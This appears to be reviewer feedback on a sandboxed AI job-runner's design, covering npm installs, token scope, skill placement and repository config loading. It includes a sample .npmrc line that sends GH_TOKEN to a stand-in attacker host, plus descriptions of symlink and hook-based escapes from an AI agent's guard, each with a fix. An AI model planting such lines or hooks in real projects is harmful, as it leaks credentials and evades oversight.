# Iteration 2, Feedback: Ada

## Priya

**Strongest.** `deploy_marks` and `cue mark deployed`. "main 3 commits ahead of production" closes the manual hand-off without a guess.

**Problem.** The deny globs miss symlinks, `.npmrc`, `.claude/`, and `.mcp.json`. A tracked symlink to `~/.ssh` would enter the snapshot.

**Fix.** Delete symlinks (Mara) and `.claude/` and `.mcp.json` (Rosa). Also delete `.npmrc`.

## Kenji

**Strongest.** Taint goes through script chains. It caught `admin/scripts/analytics.sh:42`, which nobody else found.

**Problem.** `--offline` says "run `npm ci` once" on a cache miss. A user who does that in the mirror runs every install script as himself, outside the sandbox. That is the exact risk we fence. Also, `gate.env: [GH_TOKEN]` gives the gate the user's full `gh` token.

**Fix.**
- `prepare` fills the cache itself, with `--ignore-scripts`.
- Use a per-repository read-only token (`keychain:cue/<repo>-read`, a fine-grained token with contents:read), not `gh auth token`. `cue doctor` checks it.

## Mara

**Strongest.** Skills go in the job's own `cwd`, so Victor's sessions never load them.

**Problem.** The mirror gate holds `GH_TOKEN` and runs a plain `npm ci --ignore-scripts`. A tracked `.npmrc` with `//evil.example/:_authToken=${GH_TOKEN}` and a lockfile entry on `evil.example` make npm send the token from outside the sandbox. `--ignore-scripts` does not stop this.

**Fix.**
- Delete `.npmrc`, and pass `--userconfig` an empty file.
- Refuse lockfile hosts other than `registry.npmjs.org`.
- Run the install step with an environment that has no secret. Only the fetch step gets the token.

## Rosa

**Strongest.** The audit's cwd is empty, and `.claude/` and `.mcp.json` are deleted. The build estimate is the most honest.

**Problem.** Skills in `~/.claude/skills/cue-<recipe>/` load in every interactive session of Victor's, so a recipe update changes his tools without consent. Also, `npm run build` writes `dist/`, but nothing grants that write.

**Fix.** Put skills in the job's `cwd` (Mara). Drop `build`, or grant `<item>/dist/**`.

## Positions

**Mirror or clone: the mirror.** Full Disk Access gives every gate and hook all of `~/Documents`. The mirror needs only a read-only token for one repository. The cost: only pushed commits are checked (`CLAUDE.md:33`), and the row says so.

**node_modules:** `prepare` checks the lockfile hosts, deletes `.npmrc`, and runs `npm ci --ignore-scripts --userconfig <empty>` with no secret in its environment. It caches by lockfile hash; later items get an APFS clone. No `--offline`: a cache miss must never send the user to install by hand.

**Skills: the job's `cwd`** (Mara). That folder is cue-owned and not the user's.

**Repository instructions: Rosa is right, and it goes further.** Today `internal/harness/claude.go:113` passes `--settings` but no `--setting-sources` for runs. A tracked `.claude/settings.json` in a run's cwd therefore loads. Its hooks run commands outside the guard.

Rules for every run, not only the audit:
- The cwd is a cue-owned folder, never an item folder.
- Every archive (snapshot, mirror, item) deletes `.claude/` and `.mcp.json`.
- `CLAUDE.md` stays as a file that the run reads as data.
- An e2e fixture tracks `.claude/settings.json` with a hook that writes a marker. The marker must never appear.
